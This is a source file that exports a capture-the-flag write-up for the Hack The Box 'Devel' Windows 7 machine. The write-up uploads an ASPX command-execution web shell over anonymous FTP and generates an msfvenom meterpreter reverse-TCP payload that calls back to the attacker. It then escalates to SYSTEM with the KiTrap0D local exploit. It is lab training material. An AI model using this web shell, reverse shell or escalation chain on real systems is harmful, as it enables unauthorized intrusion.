export const DEVEL_WRITEUP = String.raw`# Devel

Target: Windows 7 Enterprise (x86)

Let's start with the nmap scan on the target machine.

` + '```bash' + `
nmap -sCV <-Target IP-> -oA Devel
` + '```' + `

![1.png](1.png)

As we can see in the scan that the server allows anonymous FTP login with read/write authority in the IIS server directory.

We attempt to log in via FTP using ` + '`anonymous`' + ` (username) and no password (leave it blank and press Enter):

` + '```bash' + `
ftp <-Target IP->
` + '```' + `

![2.png](2.png)

Since Microsoft IIS supports ASP.NET, IIS must have ASP.NET execution configured and enabled.

To check whether it is enabled and whether the anonymous user has permission to upload, we create a simple script:

` + '```aspx' + `
<%@ Page Language="C#" %>
<%
    Response.Write("ASPX_EXECUTION_CONFIRMED");
%>
` + '```' + `

Save it as ` + '`test.aspx`' + ` and upload it to the FTP server using the ` + '`put`' + ` command:

![3.png](3.png)

When we access ` + '`<-Target IP->/test.aspx`' + ` you can see that ASPX execution is working.

![4.png](4.png)

Now let's check whether we can get a command executed on the target machine via this script:

` + '```aspx' + `
<%@ Page Language="C#" %>
<%@ Import Namespace="System.Diagnostics" %>

<%
try
{
    ProcessStartInfo psi = new ProcessStartInfo();
    psi.FileName = "cmd.exe";
    psi.Arguments = "/c whoami";
    psi.UseShellExecute = false;
    psi.RedirectStandardOutput = true;
    psi.RedirectStandardError = true;
    psi.CreateNoWindow = true;

    using (Process p = Process.Start(psi))
    {
        string output = p.StandardOutput.ReadToEnd();
        string error = p.StandardError.ReadToEnd();
        p.WaitForExit();

        Response.Write("<p>" + Server.HtmlEncode(output) + "</p>");
    }
}
catch (Exception ex)
{
    Response.Write(Server.HtmlEncode(ex.Message));
}
%>
` + '```' + `

Upload it to the server and load it in the browser:

![5.png](5.png)

Successful execution of ` + '`whoami`' + ` confirms that the ASP.NET application can run Windows commands using the IIS application pool's account.

Next, to gain further access and gather more information, we need a reverse shell. For this, we use ` + '`msfvenom`' + ` to generate the payload and Metasploit to set up a listener.

` + '```bash' + `
msfvenom -p windows/meterpreter/reverse_tcp LHOST=<-Your HTB VPN IP-> LPORT=1234 -f aspx -o reverse.aspx
` + '```' + `

![6.png](6.png)

Once generated, upload it to the FTP server, but don't access it yet as we have to set up a listener too. Start ` + '`msfconsole`' + `, then:

1. ` + '`use exploit/multi/handler`' + `
2. ` + '`set payload windows/meterpreter/reverse_tcp`' + `
3. ` + '`set LHOST <-HTB VPN IP->`' + `
4. ` + '`set LPORT 1234`' + `
5. ` + '`exploit`' + `

Now that we've got a shell, let's check which user we have logged in as:

![7.png](7.png)

Let's get to know more about the target:

` + '```powershell' + `
meterpreter > shell
Process 1964 created.
Channel 1 created.
Microsoft Windows [Version 6.1.7600]
Copyright (c) 2009 Microsoft Corporation.  All rights reserved.

c:\windows\system32\inetsrv>systeminfo
systeminfo

Host Name:                 DEVEL
OS Name:                   Microsoft Windows 7 Enterprise
OS Version:                6.1.7600 N/A Build 7600
OS Manufacturer:           Microsoft Corporation
OS Configuration:          Standalone Workstation
OS Build Type:             Multiprocessor Free
Registered Owner:          babis
Registered Organization:
Product ID:                55041-051-0948536-86302
Original Install Date:     17/3/2017, 4:17:31
System Boot Time:          22/11/2026, 1:23:44
System Manufacturer:       VMware, Inc.
System Model:              VMware Virtual Platform
System Type:               X86-based PC
Processor(s):              1 Processor(s) Installed.
                           [01]: x64 Family 25 Model 1 Stepping 1 AuthenticAMD ~2445 Mhz
BIOS Version:              Phoenix Technologies LTD 6.00, 12/11/2020
Windows Directory:         C:\Windows
System Directory:          C:\Windows\system32
Boot Device:               \Device\HarddiskVolume1
System Locale:             el;Greek
Input Locale:              en-us;English (United States)
Time Zone:                 (UTC+02:00) Athens, Bucharest, Istanbul
Total Physical Memory:     3.071 MB
Available Physical Memory: 2.483 MB
Virtual Memory: Max Size:  6.141 MB
Virtual Memory: Available: 5.557 MB
Virtual Memory: In Use:    584 MB
Page File Location(s):     C:\pagefile.sys
Domain:                    HTB
Logon Server:              N/A
Hotfix(s):                 N/A
Network Card(s):           1 NIC(s) Installed.
                           [01]: Intel(R) PRO/1000 MT Network Connection
                                 Connection Name: Local Area Connection 4
                                 DHCP Enabled:    Yes
                                 DHCP Server:     10.10.10.2
                                 IP address(es)
                                 [01]: 10.129.102.12
                                 [02]: fe80::44a0:7e5e:c738:430e
                                 [03]: dead:beef::614e:12e1:5036:6712
                                 [04]: dead:beef::44a0:7e5e:c738:430e
` + '```' + `

This is a Microsoft Windows 7 X86-based PC with no hotfixes installed. We use this info to find an exploit using the local exploit suggester utility.

` + '```powershell' + `
background
use post/multi/recon/local_exploit_suggester
` + '```' + `

![8.png](8.png)

Let's use:

` + '```powershell' + `
> use exploit/windows/local/ms10_015_kitrap0d
> options
` + '```' + `

![9.png](9.png)

` + '```powershell' + `
> set sessions 1
> options
` + '```' + `

Running the exploit confirms that it was successful, but the session could not be established. This happened because the exploit configured the reverse handler to use the default ` + '`eth0`' + ` interface and port instead of the HTB VPN interface, so set them like we did previously:

1. ` + '`set LHOST <-HTB VPN IP->`' + `
2. ` + '`set LPORT 1234`' + `

` + '```powershell' + `
exploit
` + '```' + `

![10.png](10.png)

Now that we have successfully exploited, check for a new session created:

` + '```powershell' + `
sessions -l
` + '```' + `

![image.png](image.png)

To use ` + '`NT AUTHORITY\\SYSTEM`' + `:

` + '```powershell' + `
sessions 2
` + '```' + `

Now all you have to do is navigate to user ` + '`babis`' + `'s desktop to get ` + '`user.txt`' + `, and to ` + '`Administrator`' + `'s desktop to get ` + '`root.txt`' + `.

Overall, this was a straightforward box, with an easy initial entry point followed by exploiting vulnerabilities to escalate privileges on the machine.

Thank you! Will come back with a new machine solved.
`;
